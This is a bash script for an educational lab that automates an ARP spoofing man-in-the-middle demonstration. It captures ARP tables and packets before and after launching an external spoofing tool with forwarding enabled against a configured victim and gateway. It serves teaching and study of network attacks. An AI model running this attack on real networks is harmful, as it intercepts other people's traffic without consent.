#!/bin/bash
# lab_demo.sh - Automated lab demonstration script
# FOR EDUCATIONAL USE ONLY - Use in isolated lab environment

echo "🧪 ARP Spoofing Lab Demonstration"
echo "================================="
echo "FOR EDUCATIONAL USE ONLY"
echo ""

# Configuration - MODIFY THESE FOR YOUR LAB
VICTIM_IP="192.168.1.10"
GATEWAY_IP="192.168.1.1"
INTERFACE="eth0"

echo "📋 Lab Configuration:"
echo "   Victim IP: $VICTIM_IP"
echo "   Gateway IP: $GATEWAY_IP"
echo "   Interface: $INTERFACE"
echo ""

# Check if running as root
if [ "$EUID" -ne 0 ]; then
    echo "❌ Please run as root: sudo $0"
    exit 1
fi

echo "🔍 Pre-attack documentation..."

# Create capture directory
mkdir -p captures
cd captures

# Capture original ARP table
echo "   Capturing original ARP table..."
arp -a > arp_before.txt
echo "   Saved to: captures/arp_before.txt"

# Start packet capture
echo "   Starting packet capture..."
tcpdump -i $INTERFACE -w capture_arp_spoof.pcap &
TCPDUMP_PID=$!
echo "   Packet capture started (PID: $TCPDUMP_PID)"

# Wait for tcpdump to initialize
sleep 2

cd ..

echo ""
echo "🚀 Starting ARP spoofing attack..."
echo "   Press Ctrl+C to stop the attack"
echo ""

# Run ARP spoofing tool
python3 arp_spoof.py --victim $VICTIM_IP --gateway $GATEWAY_IP --iface $INTERFACE --enable-forward --verbose

echo ""
echo "🛑 Attack stopped. Cleaning up..."

# Stop packet capture
kill $TCPDUMP_PID 2>/dev/null
wait $TCPDUMP_PID 2>/dev/null

# Capture post-attack ARP table
cd captures
arp -a > arp_after.txt
echo "   Post-attack ARP table saved to: captures/arp_after.txt"

echo ""
echo "📊 Lab Results Summary:"
echo "   Original ARP table: captures/arp_before.txt"
echo "   Post-attack ARP table: captures/arp_after.txt"  
echo "   Packet capture: captures/capture_arp_spoof.pcap"
echo ""
echo "🔍 Analysis commands:"
echo "   View ARP changes: diff captures/arp_before.txt captures/arp_after.txt"
echo "   Analyze packets: wireshark captures/capture_arp_spoof.pcap"
echo "   Or use: tcpdump -r captures/capture_arp_spoof.pcap -nn"
echo ""
echo "📝 For your lab report, include:"
echo "   1. Screenshots of ARP table before/after"
echo "   2. Wireshark analysis of ARP spoofing packets"
echo "   3. Evidence of traffic flowing through attacker"
echo "   4. Analysis of captured protocols and destinations"